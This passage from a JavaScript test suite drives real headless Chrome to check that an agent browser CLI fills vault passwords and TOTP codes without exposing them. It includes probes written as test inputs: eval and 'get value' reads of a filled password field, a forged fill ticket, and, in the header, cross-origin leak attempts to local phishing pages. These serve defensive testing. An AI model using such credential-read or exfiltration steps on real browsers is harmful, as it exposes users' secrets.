#!/usr/bin/env node
// test-vault-login-chrome — lane vault-login r25 PIVOT («agent locates, hub fills») on REAL headless Chrome:
//   vibespace-browser fill <@ref|selector> --vault [new:]<entry>/<field> [--generate] [--user <name>]
//
// Identical hub-side isolated-world CDP primitive as the custom kernel, driven through the REAL agent-browser binary,
// REAL browser-keeper, REAL vault-engine, REAL browser-logins, REAL browser-dialogs, REAL routes, REAL Vault-window UI
// (`src/lib/vault-login-row.js`), and shipped CLI (under Mart's 2026-11-10 Ruling A: 3 honest promises + accidental-leak/phishing fences):
//   ① `vibespace-browser login` is retired (`[login_retired]`); `snapshot -i` -> `fill @ref --vault` fills one-step (`/one`),
//      Google-like two-step controlled (`/two`) + paired TOTP (`/totp`) forms via short-socket `queryAXTree` and
//      main-world `input.value` (Ruling 4 & 5a), refusing accidental `eval` / `get value` / `screenshot` with `409 [login_fill_live]`
//      before submit and carrying ZERO secret in `Runtime.evaluate` strings or agent output.
//   ② Non-navigating SPA submit (`/spa`) sends `input.value`, then Hub wipes `#sp.value === ''` and lifts `409` accidental-read fence (Ruling 4).
//   ③ `new:<site>#bob/password --generate` (`/register`) + `L2` real Chrome clicks on `.vw-login-confirm` & `.vw-login-discard`
//      against `GET/POST /api/vault/web-logins` for `rev >= 2` password changes and post-floor re-registrations (Ruling 1 & 5 + L2).
//   ④ Origin/field/grant gates & accidental-leak/phishing guards on REAL Chrome: `L5`+`N5` accidental focus-steal guards
//      (`[login_form_changed]`, 0 `Input.insertText`, 0 decoy chars/events), `<iframe>` (`[login_in_frame]`), `<input type="text">`
//      (`[login_bad_field]`), `L4` two-tab `@ref` isolation (`[target_not_found]`, 0 `Input.insertText`, background tab untouched),
//      cross-origin page (`[login_phishing]`), `L1`+`N4` accidental cross-origin leak fence (`urlencoded`, `json`, `multipart/form-data`,
//      `text/plain`, `GET ?q=btoa(pw)`, fail-closed `application/octet-stream` & scan caps -> `BlockedByClient`, harmless `FormData` allowed,
//      same-origin all 5 allowed), `N1` fail-closed fence across mode flips, the SHAPE S leg with the persisted hold (a cold restart holds the tab waiting for the vault; once it opens the tab follows its kind), and `M1` `vault_locked` (`423`, 0 CDP calls).
//   ⑤ Zero-secret & zero-digest byte sweep across all output surfaces AND all files on disk (Ruling 5c / RULE 5′) +
//      6 named RED mutants (`origin-gate-removed`, `read-fence-removed`, `mask-wipe-removed`, `multipart-branch-removed`,
//      `secretNames-without-rev`, `async-focus-seam`) on REAL Chrome.
import fs from 'node:fs';
import path from 'node:path';
import http from 'node:http';
import crypto from 'node:crypto';
import { monitorEventLoopDelay } from 'node:perf_hooks';
import { spawn, execFileSync } from 'node:child_process';
import { createRequire } from 'node:module';
import { scratch, freePort, endRootedProcesses, driverArgs, landedFile } from './scratch.mjs';
import { socketPlaces, driverEnv } from './lib/keeper-record-ends.mjs';   // 主开发 r9983 (e) (B-1279): its keeper on the run's own short socket folder; r10392: every start through THE ONE SCRUB
import { DRIVER } from './scratch.mjs';   // the ONE sentence a driver-less skip begins with (主开发 r2095)
import { mutantCopies, copiesCensus } from './mutant-copy.mjs';
import { startLoginPages } from './fixtures/login-pages.mjs';

const HEADLESS_SETTING = (k) => (k === 'browser.noDisplayMode' ? 'headless' : undefined);
const require = createRequire(import.meta.url);
const REPO = new URL('..', import.meta.url).pathname.replace(/\/$/, '');
const express = require('express');
const CM = require('../src/server/cdp-mediator.js');
const Kk = require('../src/server/browser-keeper.js');
const Ff = require('../src/browser-facts.js');
const D = require('../src/server/browser-dialogs.js');
const L = require('../src/server/browser-logins.js');
const LF = require('../src/server/browser-login-fill.js');
const BL = require('../src/browser-login.js');
const VE = require('../src/server/vault-engine.js');
const GS = require('../src/server/grants-store.js');
const VT = require('../src/server/vault-totp.js');
const T = require('../src/totp.js');
const VRm = require('../src/routes/vault.js');
const esbuild = require('esbuild');

let pass = 0, fail = 0, skipped = 0;
const SUITE_LOG_FILE = process.env.VAULT_LOGIN_CHROME_LOG || '';
if (SUITE_LOG_FILE) {
  try { fs.writeFileSync(SUITE_LOG_FILE, ''); } catch {}
  const origLog = console.log.bind(console);
  const origErr = console.error.bind(console);
  console.log = (...a) => { origLog(...a); try { fs.appendFileSync(SUITE_LOG_FILE, a.map(String).join(' ') + '\n'); } catch {} };
  console.error = (...a) => { origErr(...a); try { fs.appendFileSync(SUITE_LOG_FILE, a.map(String).join(' ') + '\n'); } catch {} };
}
const ok = (c, n, extra) => {
  if (c) { pass++; console.log('  ✓ ' + n); }
  else { fail++; console.error('  ✗ ' + n + (extra !== undefined ? '\n    ' + String(typeof extra === 'string' ? extra : JSON.stringify(extra)).slice(0, 900) : '')); }
  return !!c;
};
// B-0d3e: a red control's product edit, its anchor judged BY NAME — any count but one (for 'all' / 'join' / 'first' or a /g
// anchor: none) is a red row of this suite's own check naming the anchor and the file; the copy is then built as before (nothing
// crashes). 'first' = an anchor the product holds more than once today: the first one is patched, as it always was
function editAnchor(text, from, to, file, mode = 'one') {
  const t = String(text), re = from instanceof RegExp, many = mode !== 'one' || (re && from.global);
  const n = re ? [...t.matchAll(new RegExp(from.source, from.flags.replace(/[gy]/g, '') + 'g'))].length : t.split(String(from)).length - 1;
  if (many ? n === 0 : n !== 1) { const shown = re ? String(from) : JSON.stringify(String(from)).slice(0, 100); ok(false, `ANCHOR (${file}): ${shown} — found ${n} times, ${many ? 'at least one' : 'one'} meant: the copy is not the control it says`); }
  return mode === 'join' ? t.split(from).join(to) : mode === 'all' ? t.replaceAll(from, to) : t.replace(from, to);
}
const skip = (n) => { skipped++; console.log('  ⊘ SKIP ' + n); };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
async function until(fn, ms = 6000, step = 25) {
  const t0 = Date.now();
  for (;;) {
    let v; try { v = await fn(); } catch { v = false; }
    if (v) return v;
    if (Date.now() - t0 > ms) return null;
    await sleep(step);
  }
}

// 主开发 r10392 (B-1279, lane bl-ci's print: a driver start outside the one scrub is counted by no law): EVERY START of this suite —
// the driver's version ask, each world's keeper runtime and facts, the command's own child — takes its environment from THE ONE
// SCRUB (scripts/lib/keeper-record-ends.mjs driverEnv): a temp folder, a runtime folder and a home of the run's own under the
// suite's scratch root, the run's own socket folder (VIBESPACE_BROWSER_SOCKET_BASE), the runner's names dropped; the session's bus,
// displays, runtime and temp folder never handed (the keeper launches headless: no display is the run's). Each world then sets its
// OWN home and runtime folder after the scrub, as before. No debt row.
const ROOT = scratch('vlogin-chrome');
fs.rmSync(ROOT, { recursive: true, force: true });
fs.mkdirSync(ROOT, { recursive: true });
const RUN_TMP = path.join(ROOT, 'run-tmp'), RUN_XDG = path.join(ROOT, 'run-xr'), RUN_HOME = path.join(ROOT, 'run-home');
for (const d of [RUN_TMP, RUN_XDG, RUN_HOME]) fs.mkdirSync(d, { recursive: true, mode: 0o700 });
const BASE_ENV = driverEnv({ ...process.env }, { roots: [ROOT], tmp: RUN_TMP, xdg: RUN_XDG, home: RUN_HOME, runnerNames: false });
const REAL_AB = (() => { try { return Ff.binaryResolver('agent-browser', BASE_ENV)(); } catch { return null; } })();
let ver = null;
try { ver = REAL_AB ? execFileSync(REAL_AB, ['--version'], { encoding: 'utf8', timeout: 8000, env: BASE_ENV }).trim() : null; } catch { }
if (!ver) {
  console.error(`SKIPPED: ${DRIVER.skip} no agent-browser on PATH (PATH=${BASE_ENV.PATH || ''})`);
  process.exit(2);
}

const VAULT_UI_BUNDLE = esbuild.buildSync({
  stdin: {
    contents: `import { loadLogins, loginExtras } from './src/lib/vault-login-row.js';
import { loginHeld, showLoginGrantPicker, showAnySiteDialog, showAnyAccountDialog } from './src/lib/vault-login-grants.js';
const DOORS = { held: loginHeld, grant: showLoginGrantPicker, anySite: showAnySiteDialog, anyAccount: showAnyAccountDialog };   // the Vault window's (its «Use for…» opens)
window.__mountVaultRows = async () => {
  const root = document.getElementById('rows');
  root.textContent = '';
  const data = await loadLogins();
  window.__lastLoginsData = data;
  for (const e of (data && data.entries) || []) {
    const rowDiv = document.createElement('div');
    rowDiv.dataset.entry = e.name;
    rowDiv.dataset.user = e.user || '';
    const { box, doors } = loginExtras({ entry: e.name }, data, { refresh: () => window.__mountVaultRows(), doors: DOORS });
    rowDiv.append(box, ...doors);
    root.append(rowDiv);
  }
  window.__vaultRowsReady = true;
};
window.__mountVaultRows();`,
    resolveDir: REPO,
    sourcefile: 'vault-ui-test-entry.js',
  },
  bundle: true,
  write: false,
  format: 'iife',
  platform: 'browser',
}).outputFiles[0].text;
const VAULT_UI_HTML = `<!doctype html><html><head><meta charset="utf-8"><title>Vault Web Logins UI</title></head><body><div id="rows"></div><script>${VAULT_UI_BUNDLE}</script></body></html>`;

let cleaned = false;
const cleanup = () => {
  if (cleaned) return;
  cleaned = true;
  try { endRootedProcesses(ROOT); } catch { }
  try { fs.rmSync(ROOT, { recursive: true, force: true }); } catch { }
};
process.on('exit', cleanup);
for (const sg of ['SIGINT', 'SIGTERM']) process.on(sg, () => { cleanup(); process.exit(130); });

console.log(`agent-browser: ${REAL_AB} (${ver})`);

// B-33da (主开发 r8422): a refusal's OWN code — the LAST «[code]» ending a line of the tool's error text. The driver's profile line comes
// first and ends in a bracketed word of its own («[default]»): never the code
const refusalCodeOf = (err) => { const all = [...String(err || '').split('\n').filter((l) => !/^profile:/.test(l)).join('\n').matchAll(/\[([a-z_]+)\]\s*$/gm)]; return all.length ? all[all.length - 1][1] : null; };
const pwOf = (tag) => [tag, crypto.randomBytes(6).toString('hex'), 'Vq', String(crypto.randomInt(10, 99))].join('-');
const secretNeedles = (v) => {
  if (!v) return [];
  const b = Buffer.from(String(v), 'utf8');
  const raw = b.toString('utf8');
  const d256 = crypto.createHash('sha256').update(b).digest();
  const d1 = crypto.createHash('sha1').update(b).digest();
  const d512 = crypto.createHash('sha512').update(b).digest();
  return [
    raw, encodeURIComponent(raw),
    b.toString('hex'), b.toString('base64'), b.toString('base64url'),
    d256.toString('hex'), d256.toString('hex').toUpperCase(), d256.toString('base64'), d256.toString('base64url'),
    d1.toString('hex'), d1.toString('base64'),
    d512.toString('hex'), d512.toString('base64'),
  ].filter((x) => x && x.length >= 6);
};
const walkFiles = (dir) => {
  if (!fs.existsSync(dir)) return [];
  return fs.readdirSync(dir, { withFileTypes: true }).flatMap((e) => {
    const p = path.join(dir, e.name);
    return e.isDirectory() ? walkFiles(p) : e.isFile() ? [p] : [];
  });
};

const WSBase = require('ws').WebSocket;
const countingWS = (sent, recv = null) => class extends WSBase {
  constructor(url, opts) {
    super(url, opts);
    if (Array.isArray(recv)) {
      this.on('message', (data) => {
        try {
          const s = typeof data === 'string' ? data : data.toString('utf8');
          const m = JSON.parse(s);
          if (m && m.method) { const ti = (m.method === 'Target.targetCreated' || m.method === 'Target.targetInfoChanged') && m.params && m.params.targetInfo && m.params.targetInfo.type === 'iframe' ? m.params.targetInfo : null; recv.push({ method: m.method, bytes: s.length, ...(ti ? { frame: { id: String(ti.targetId || ''), url: String(ti.url || '').slice(0, 300), parent: ti.parentFrameId ? String(ti.parentFrameId) : null } } : {}) }); } // B-5f2e round 2
        } catch { }
      });
    }
  }
  send(data, ...rest) {
    try {
      const m = JSON.parse(String(data));
      if (m && m.method) sent.push({ method: m.method, params: m.params || {}, text: String(data) });
    } catch { }
    return super.send(data, ...rest);
  }
};

const foreignBodyLeakedSecret = (rows, sec) => {
  const needles = secretNeedles(sec);
  for (const x of Array.isArray(rows) ? rows : []) {
    const hay = [x?.path || '', x?.search || '', x?.raw || '', JSON.stringify(x?.body || {})].join('\n');
    if (needles.some((ndl) => hay.includes(ndl))) return true;
  }
  return false;
};

// B-21cc, ALSO CURED: the ref is read with the TREE's parser — anywhere in the bracket after the name («[required, ref=e3]»); a
// bracket exactly «[ref=…]» found no ref on an attributed field, and the legs' CSS fallbacks would have hidden the miss.
// Its box run (int361 r1187, 0e1096d9d): a label regex matches a whole LINE, so /Account/i also matched the heading «Sign in with
// your account» [level=1, ref=e18] — whose attributed bracket the old finder could not read, so it skipped the heading BY ACCIDENT.
// A finder of fields says so: it returns the ref of a field or a button, never of a structural line (a heading, a frame, a text).
const STRUCTURAL_ROLES = new Set(['heading', 'iframe', 'paragraph', 'text', 'statictext', 'generic', 'img', 'image', 'list', 'listitem', 'region', 'group', 'document', 'main', 'navigation', 'banner', 'contentinfo', 'separator']);
const findRef = (snapOut, labelRe) => {
  const PV = require(path.join(REPO, 'src/browser-verbs.js'));
  for (const line of String(snapOut || '').split('\n')) {
    if (!labelRe.test(line)) continue;
    const r = PV.parseSnapshotRefs(line)[0];
    if (r && r.ref && !STRUCTURAL_ROLES.has(r.role)) return r.ref;
  }
  return null;
};

const MUT = mutantCopies('vlogin-chrome', REPO);
const pages = await startLoginPages();
const evilPages = await startLoginPages();
const evilPagesN4 = await startLoginPages();
const evilPagesN1 = await startLoginPages();
const evilPagesRapid = await startLoginPages();

async function world(tag) {
  const W = path.join(ROOT, tag);
  const KH = path.join(W, 'h'), KXD = path.join(W, 'x'), VD = path.join(W, 'vault'), KD = path.join(W, 'data');
  for (const d of [path.join(KH, '.agent-browser'), KXD, VD, KD]) fs.mkdirSync(d, { recursive: true, mode: 0o700 });
  fs.writeFileSync(path.join(KH, '.agent-browser', 'config.json'), JSON.stringify({ args: driverArgs('--no-sandbox', '--ignore-certificate-errors'), ...(process.env.VS_CHROME && fs.existsSync(process.env.VS_CHROME) ? { executablePath: process.env.VS_CHROME } : {}) }), { mode: 0o600 });   // (lane chrome-157: VS_CHROME — a Chrome for Testing build for the real-browser claim, as the other chrome suites take it)   // (主开发's must-hold, a form posting to a sibling host: *.example.com — IANA's reserved name — resolves to loopback in this scratch browser only, its https served with a certificate the scene makes; no lookup and no request leaves the box)
  const hostBrowsers = path.join(process.env.HOME || '/root', '.agent-browser', 'browsers');
  const localBrowsers = path.join(KH, '.agent-browser', 'browsers');
  if (fs.existsSync(hostBrowsers) && !fs.existsSync(localBrowsers)) {
    try { fs.symlinkSync(hostBrowsers, localBrowsers); } catch { }
  }
  const kenv = { ...BASE_ENV, HOME: KH, XDG_RUNTIME_DIR: KXD, TMPDIR: RUN_TMP };   // r10392: the run's own temp folder named LAST (the scrub judge reads the last setter)
  const KEY = 'bk-0000f1a1';
  const live = new Set([KEY]);
  const logs = [], traced = [], audited = [];
  const med = CM.create({ log: { log: (l) => logs.push(String(l)), warn: (l) => logs.push(String(l)) } });
  await med.listen();
  const fencesByDialogs = new WeakMap();
  let lastFence = null;
  const origSetLoginFence = med.setLoginFence.bind(med);
  med.setLoginFence = (f) => { lastFence = f; return origSetLoginFence(f); };
  const kk = Kk.create({ ...socketPlaces(),   // 主开发 r9983 (e): the run's own short socket folder, both places
    dataDir: KD, homeDir: KH, env: () => kenv, serverSetting: HEADLESS_SETTING, liveKeys: () => live,
    runtime: Ff.createBrowserRuntime({ env: kenv, tmpDir: RUN_TMP }), facts: Ff.createBrowserFacts({ env: kenv }),
    log: { log: (l) => logs.push(String(l)), warn: (l) => logs.push(String(l)), error: (l) => logs.push(String(l)) },
    install: false, tickMs: 3600e3, mediator: med,
  });
  const subWatchKeeper = { ...kk, mediator: () => null };
  const prof = kk.createProfile({ label: 'Login ' + tag }, { owner: { kind: 'instance', id: null } });
  const eng = VE.create({ dataDir: VD, kdf: { N: 1024, r: 8, p: 1 }, log: { log() { }, warn() { }, error() { } }, idleTimer: false });
  const VPW = ['vault', crypto.randomBytes(4).toString('hex'), 'pass'].join('-');
  await eng.setup(VPW);
  const grants = GS.create({ memory: true });
  const totp = VT.create({ dataDir: VD, vault: eng, log: (l) => logs.push(String(l)) });
  const fy = [];
  const logins = L.create({
    vault: eng, grants: () => grants, totpCode: (n, o) => totp.codeForLogin(n, o),
    forYou: { add: (pid, it) => { const id = 'fy-' + (fy.length + 1); fy.push({ id, pid, it, status: 'open' }); return id; }, resolve: (id) => { const r = fy.find((x) => x.id === id); if (r) r.status = 'done'; } },
    log: (l) => logs.push(String(l)),
  });
  const TOKEN = 'vsst_vlogin_' + tag;
  const sessions = new Map([['sess-' + tag, {
    agentToken: TOKEN, _browserKey: KEY, _browserVariant: 'D', _browserEnv: null,
    name: 'Chat ' + tag, cwd: W, backendSessionId: 'conv-1',
  }]]);
  const cdpSent = [], cdpRecv = [], watchEvents = [];
  const holdersRef = { list: [{ browserKey: KEY, sessionId: 'sess-' + tag }] };
  const dialogs = D.create({
    keeper: kk, WebSocketImpl: countingWS(cdpSent, cdpRecv),
    log: { warn: (l) => logs.push(String(l)), log: (l) => logs.push(String(l)) },
    leaseCountOf: (pid) => new Set(((kk.list().leases) || []).filter((l) => l && l.profileId === pid && l.browserKey).map((l) => l.browserKey)).size,
    holdersOf: () => holdersRef.list,
    logins,
    conversationOf: () => ({ cid: 'conv-1', name: 'Chat ' + tag }),
  });
  if (lastFence) fencesByDialogs.set(dialogs, lastFence);
  dialogs.onChange((ev) => watchEvents.push(ev));
  kk.setStuckSource((bk) => dialogs.stuckForKey(bk));
  const origAudit = kk.audit.bind(kk);
  kk.audit = (row) => { audited.push(row); return origAudit(row); };
  const R = require('../src/routes/browser.js');
  const swapDialogs = (nextDialogs) => {
    if (!fencesByDialogs.has(nextDialogs) && lastFence) fencesByDialogs.set(nextDialogs, lastFence);
    const f = fencesByDialogs.get(nextDialogs);
    if (f) origSetLoginFence(f);
    kk.setStuckSource((bk) => nextDialogs.stuckForKey(bk));
    R.setup({ keeper: kk, activeSessions: sessions, dialogs: nextDialogs, logins, tasksForSession: () => ['tg-1'], traceDialogAct: (act) => traced.push(act) });
  };
  swapDialogs(dialogs);
  const app = express(); app.use(express.json({ limit: '50mb' }));
  VRm.registerVaultRoutes(app, { vault: eng, activeSessions: sessions, logins, who: () => 'owner', log: (l) => logs.push(String(l)) });
  app.get('/vault-ui-test', (_req, res) => { res.setHeader('Content-Type', 'text/html; charset=utf-8'); res.end(VAULT_UI_HTML); });
  app.use(R.router);
  const srv = http.createServer(app); const port = await freePort(); await new Promise((r) => srv.listen(port, '127.0.0.1', r));
  const apiUrl = `http://127.0.0.1:${port}`;
  // B-33da (主开发 r8426): THE SUITE ENDS WHAT IT OPENED. Since the shared end was narrowed on the train it leaves this suite's browsers (the
  // driver's daemon detaches: no lineage). So the run NAMES, by pid and start, what the keeper's OWN records name along the run (each
  // profile's driver daemon and its browser, kept as they move), and at its end the trees of those while they live (children read
  // off each named process's own task list). Then THE PRODUCT's OWN CLOSING VERBS, bounded: the keeper's stop for every profile, the
  // conversation's detach. Then each named identity is read again: what stands is the suite's own red. The suite signals nothing
  // itself; anything it cannot show as its own is said and left (the shared end's own lines)
  const named = new Map();   // `${pid}:${start}` → { pid, starttime, as, profileId }
  const statOf = (pid) => { try { const st = fs.readFileSync(`/proc/${pid}/stat`, 'latin1'); const f = st.slice(st.lastIndexOf(')') + 2).split(' '); return { state: f[0], starttime: Number(f[19]) }; } catch { return null; } };
  const nameId = (pid, starttime, as, profileId) => { if (!(Number(pid) > 1) || starttime == null || !Number.isFinite(Number(starttime))) return; const k = `${pid}:${starttime}`; if (!named.has(k)) named.set(k, { pid: Number(pid), starttime: Number(starttime), as, profileId }); };
  const ownProfiles = new Set([prof.id]);
  const noteOwn = () => { for (const p of ownProfiles) { try { const r = kk.browserOf(p); if (!r) continue; nameId(r.pid, r.starttime, 'the driver daemon', p); if (r.browser) nameId(r.browser.pid, r.browser.starttime, 'its browser', p); } catch { } } };
  kk.onChange(noteOwn);
  const standsAs = (id) => { const st = statOf(id.pid); return !!st && st.starttime === id.starttime && st.state !== 'Z'; };
  const kinOf = (id, depth = 0) => {
    if (depth > 6 || !standsAs(id)) return;   // a child list read only while the named process is still the one named
    let tasks = []; try { tasks = fs.readdirSync(`/proc/${id.pid}/task`); } catch { return; }
    for (const t of tasks) {
      let kids = []; try { kids = String(fs.readFileSync(`/proc/${id.pid}/task/${t}/children`, 'utf8')).trim().split(/\s+/).map(Number).filter((n) => n > 1); } catch { continue; }
      for (const c of kids) { const st = statOf(c); if (!st) continue; const k = `${c}:${st.starttime}`; if (named.has(k)) continue; const kid = { pid: c, starttime: st.starttime, as: `a child of ${id.as}`, profileId: id.profileId }; named.set(k, kid); kinOf(kid, depth + 1); }
    }
  };
  const endOwn = async ({ boundMs = 30000 } = {}) => {
    try { for (const p of Object.keys((kk.list() || {}).browsers || {})) ownProfiles.add(p); } catch { }
    noteOwn();
    for (const id of [...named.values()]) kinOf(id);
    const said = [];
    const bounded = (p, what) => Promise.race([Promise.resolve(p).then((v) => ({ v }), (e) => ({ said: `${what}: ${(e && e.message) || e}` })), new Promise((r) => { const t = setTimeout(() => r({ said: `${what}: no answer in ${boundMs} ms` }), boundMs); if (t.unref) t.unref(); })]);
    for (const p of ownProfiles) {
      const a = await bounded(kk.stop(p, { why: 'user' }), `the keeper's stop of ${p}`);
      if (a.said) said.push(a.said); else if (a.v && a.v.state !== 'stopped') said.push(`the keeper's stop of ${p}: its record says «${a.v.state}»${a.v.lastError ? ` (${String(a.v.lastError).slice(0, 200)})` : ''}`);
    }
    try { kk.detach({ profileId: prof.id, browserKey: KEY, by: 'user' }); } catch (e) { said.push(`the conversation's detach: ${(e && e.message) || e}`); }
    let standing = [...named.values()].filter(standsAs);
    for (let i = 0; i < 12 && standing.length; i++) { await sleep(250); standing = [...named.values()].filter(standsAs); }
    return { named: named.size, standing, said };
  };
  await kk.attach({ profileId: prof.id, browserKey: KEY, sessionId: 'sess-' + tag, by: 'user' });
  noteOwn();
  const PASSWD = path.join(W, 'passwd.cjs');
  fs.writeFileSync(PASSWD, `const os = require('os'); const real = os.userInfo; os.userInfo = (o) => ({ ...real(o), homedir: ${JSON.stringify(KH)} });\n`);
  const env = { ...BASE_ENV, HOME: KH, XDG_RUNTIME_DIR: KXD, VIBESPACE_API: apiUrl, VIBESPACE_SESSION_TOKEN: TOKEN, VIBESPACE_SESSION_CWD: W, TMPDIR: RUN_TMP };   // r10392 (B-2241 too): the command's own child gets the run's own temp folder
  const cli = (args, { timeoutMs = 45000 } = {}) => new Promise((resolve) => {
    const c = spawn(process.execPath, ['--require', PASSWD, path.join(REPO, 'data/bin/vibespace-browser'), ...args], { env, cwd: W });
    let out = '', err = ''; c.stdout.on('data', (d) => { out += d; }); c.stderr.on('data', (d) => { err += d; });
    const t = setTimeout(() => c.kill('SIGKILL'), timeoutMs);
    c.on('exit', (code) => { clearTimeout(t); noteOwn(); resolve({ code, out, err }); });   // r8426: the records' word after each call
  });
  const vaultAuditRaw = () => { try { return fs.readFileSync(landedFile(path.join(VD, VE.AUDIT_FILE)), 'utf8'); } catch { return ''; } };
  const close = async () => { dialogs.shutdown(); kk.shutdown(); await med.shutdown(); eng.close(); await new Promise((r) => { srv.close(() => r()); srv.closeAllConnections(); }); };
  return { W, VD, KD, VPW, apiUrl, token: TOKEN, kk, subWatchKeeper, prof, eng, grants, totp, logins, fy, dialogs, swapDialogs, holdersRef, watchEvents, cli, logs, traced, audited, cdpSent, cdpRecv, vaultAuditRaw, close, endOwn };
}

let W_MAIN = null;   // r8426: the main world, for its end
try {
  ok(!('DBUS_SESSION_BUS_ADDRESS' in BASE_ENV), 'D-Bus session bus address is unset in the heavy suite environment');
  let w = null;
  let launchErr = null;
  try { w = await world('main'); } catch (e) { launchErr = e; w = null; }
  W_MAIN = w;   // r8426: its end runs in the finally, red or green alike, BEFORE its hub closes
  if (!w) {
    await pages.close();
    await evilPages.close();
    await evilPagesN4.close();
    await evilPagesN1.close();
    await evilPagesRapid.close();
    cleanup();
    console.error(`SKIPPED: the keeper could not launch Chrome here (${launchErr && launchErr.message})`);
    process.exit(2);
  }
  {
    const SITE = pages.origin;
    const EVIL = evilPages.origin;
    const EVIL_N4 = evilPagesN4.origin;
    const EVIL_N1 = evilPagesN1.origin;
    const EVIL_RAPID = evilPagesRapid.origin;
    const bdSrcRapid = fs.readFileSync(path.join(REPO, 'src/server/browser-dialogs.js'), 'utf8');
    const BD_M12_SHARED = MUT.load('src/server/browser-dialogs.js', editAnchor(editAnchor(bdSrcRapid,
      'const myActiveFill = !checkOnly ? {', 'const myActiveFill = false ? {', "src/server/browser-dialogs.js"),
      'if (myActiveFill) {\n          if (myActiveFill.crossNav) {', 'if (false && myActiveFill) {\n          if (myActiveFill.crossNav) {', "src/server/browser-dialogs.js"),
    'r26-active-fill-fence-removed');
    const USER = 'alice@example.test';
    const PW = pwOf('chrome-pw');
    const SEED_B32 = T.base32Encode(crypto.randomBytes(20));
    const cliTranscripts = [];
    const run = async (args) => { const r = await w.cli(args); cliTranscripts.push(`${args.join(' ')}\nOUT:${r.out}\nERR:${r.err}`); return r; };
    // 主开发 r5790: a record the vault does not hold is a RED LINE with its facts, never an uncaught throw — the legs after it still run
    const recOf = (name, eng = w.eng) => { try { const g = eng.secretGet(name); return g && g.value ? BL.recordOf(g.value.toString('utf8')) : null; } catch { return null; } };

    ok(w.totp.addEntry({ seed: SEED_B32, name: 'google-like' }, { who: 'owner' }).ok, 'owner sealed paired TOTP seed in vault');
    ok(w.logins.addOwn({ origin: SITE, username: USER, password: PW, totpName: 'google-like' }).ok, 'owner sealed web login for loopback site');
    ok(w.logins.grant(`web-login:${SITE}#${USER}`, 'any-account', 'session:conv-1').ok, 'owner granted site logins to conversation');

    console.log('① Retired `login` verb + `snapshot -i` -> `fill @ref --vault` on native (`/one`) and controlled two-step + TOTP (`/two` -> `/totp`)');
    {
      let r = await run(['open', `${SITE}/one`]);
      ok(r.code === 0 && w.dialogs.kernelFactOf(w.prof.id) === false, 'opened /one on real standard Chrome (kernelFactOf === false)', r);

      const ret = await run(['login']);
      ok(ret.code === 1 && /\[login_retired\]/.test(ret.err) && /fill @ref --vault/.test(ret.err), 'RULING 3: `vibespace-browser login` exits 1 [login_retired] teaching snapshot + fill --vault');

      const snap1 = await run(['snapshot', '-i']);
      const uRef = findRef(snap1.out, /User/i) || '#u';
      const pRef = findRef(snap1.out, /Password/i) || '#p';
      const subRef = findRef(snap1.out, /Sign in/i) || 'button[type=submit]';
      ok(snap1.code === 0 && uRef.startsWith('@') && pRef.startsWith('@'), 'snapshot -i discovered @refs for User and Password on real Chrome', { uRef, pRef, subRef });

      const fu = await run(['fill', uRef, '--vault', `${SITE}#${USER}/user`]);
      const fp = await run(['fill', pRef, '--vault', `${SITE}#${USER}/password`]);
      ok(fu.code === 0 && fp.code === 0 && /Receipt vr-[0-9a-f]{12}\./.test(fp.out) && !fp.out.includes(PW) && !fp.err.includes(PW),
        'RULING 5a: `fill @ref --vault` fills user and password via Hub AXTree backendNodeId with receipt and zero secret in output', { fu: fu.out.trim(), fp: fp.out.trim() });

      // Ruling 4: read fence blocks eval / get value / screenshot BEFORE submit!
      const evBlocked = await run(['eval', "document.querySelector('#p').value"]);
      const gvBlocked = await run(['get', 'value', '#p']);
      const ssBlocked = await run(['screenshot']);
      const forgedResolve = await fetch(`${w.apiUrl}/api/agent/browser/resolve`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${w.token}` },
        body: JSON.stringify({ handle: w.prof.label, argv: ['eval', "document.querySelector('#p').value"], wrapper: true, vaultFill: true, fillTicket: 'vft_forged_chrome_ticket_123456' }),
      });
      const forgedJson = await forgedResolve.json().catch(() => null);
      ok(evBlocked.code === 1 && /\[login_fill_live\]/.test(evBlocked.err)
        && gvBlocked.code === 1 && /\[login_fill_live\]/.test(gvBlocked.err)
        && ssBlocked.code === 1 && /\[login_fill_live\]/.test(ssBlocked.err)
        && forgedResolve.status === 409 && forgedJson?.code === 'login_fill_live',
        'RULING 4 + A2: eval, get value, screenshot, and forged /resolve {vaultFill:true} are refused 409 [login_fill_live] while filled password stands unsubmitted');

      pages.clear();
      const clk = await run(['click', subRef]);
      const gotOne = await until(() => pages.received().find((x) => x.path === '/done/one'));
      ok(clk.code === 0 && Boolean(gotOne) && gotOne.body.username === USER && gotOne.body.password === PW,
        'RULING 4: native form submit posts main-world input.value to /done/one', gotOne && { path: gotOne.path, u: gotOne.body.username, pwMatch: gotOne.body.password === PW });

      // Two-step Google-like controlled form (`/two`) -> `/totp`
      pages.clear();
      await run(['open', `${SITE}/two`]);
      const snap2a = await run(['snapshot', '-i']);
      const idRef = findRef(snap2a.out, /Email or phone/i) || '#identifierId';
      const next1Ref = findRef(snap2a.out, /\bNext\b/i) || '#idNext';
      await run(['fill', idRef, '--vault', `${SITE}#${USER}/user`]);
      await run(['click', next1Ref]);
      await until(async () => { const s = await w.cli(['snapshot', '-i']); return findRef(s.out, /Enter your password/i); });
      const snap2b = await run(['snapshot', '-i']);
      const pw2Ref = findRef(snap2b.out, /Enter your password/i) || 'input[name=Passwd]';
      const next2Ref = findRef(snap2b.out, /\bNext\b/i) || '#pwNext';
      const fp2 = await run(['fill', pw2Ref, '--vault', `${SITE}#${USER}/password`]);
      await run(['click', next2Ref]);
      const gotTwo = await until(() => pages.received().find((x) => x.path === '/done/two'));
      await until(async () => { const s = await w.cli(['snapshot', '-i']); return findRef(s.out, /Enter code/i); });
      const snapTotp = await run(['snapshot', '-i']);
      const otpRef = findRef(snapTotp.out, /Enter code/i) || '#totpPin';
      const otpNextRef = findRef(snapTotp.out, /\bNext\b/i) || '#totpNext';
      const fotp = await run(['fill', otpRef, '--vault', `${SITE}#${USER}/otp`]);
      await run(['click', otpNextRef]);
      const gotTotp = await until(() => pages.received().find((x) => x.path === '/done/totp'));
      const totpHmac = (alg, k, m) => crypto.createHmac(String(alg).toLowerCase(), Buffer.from(k)).update(Buffer.from(m)).digest();
      ok(fp2.code === 0 && fotp.code === 0 && Boolean(gotTwo) && gotTwo.body.identifier === USER && gotTwo.body.Passwd === PW
        && Boolean(gotTotp) && T.verify(T.base32Decode(SEED_B32).bytes, String(gotTotp.body.code || ''), { now: Date.now(), window: 1, hmac: totpHmac }).ok,
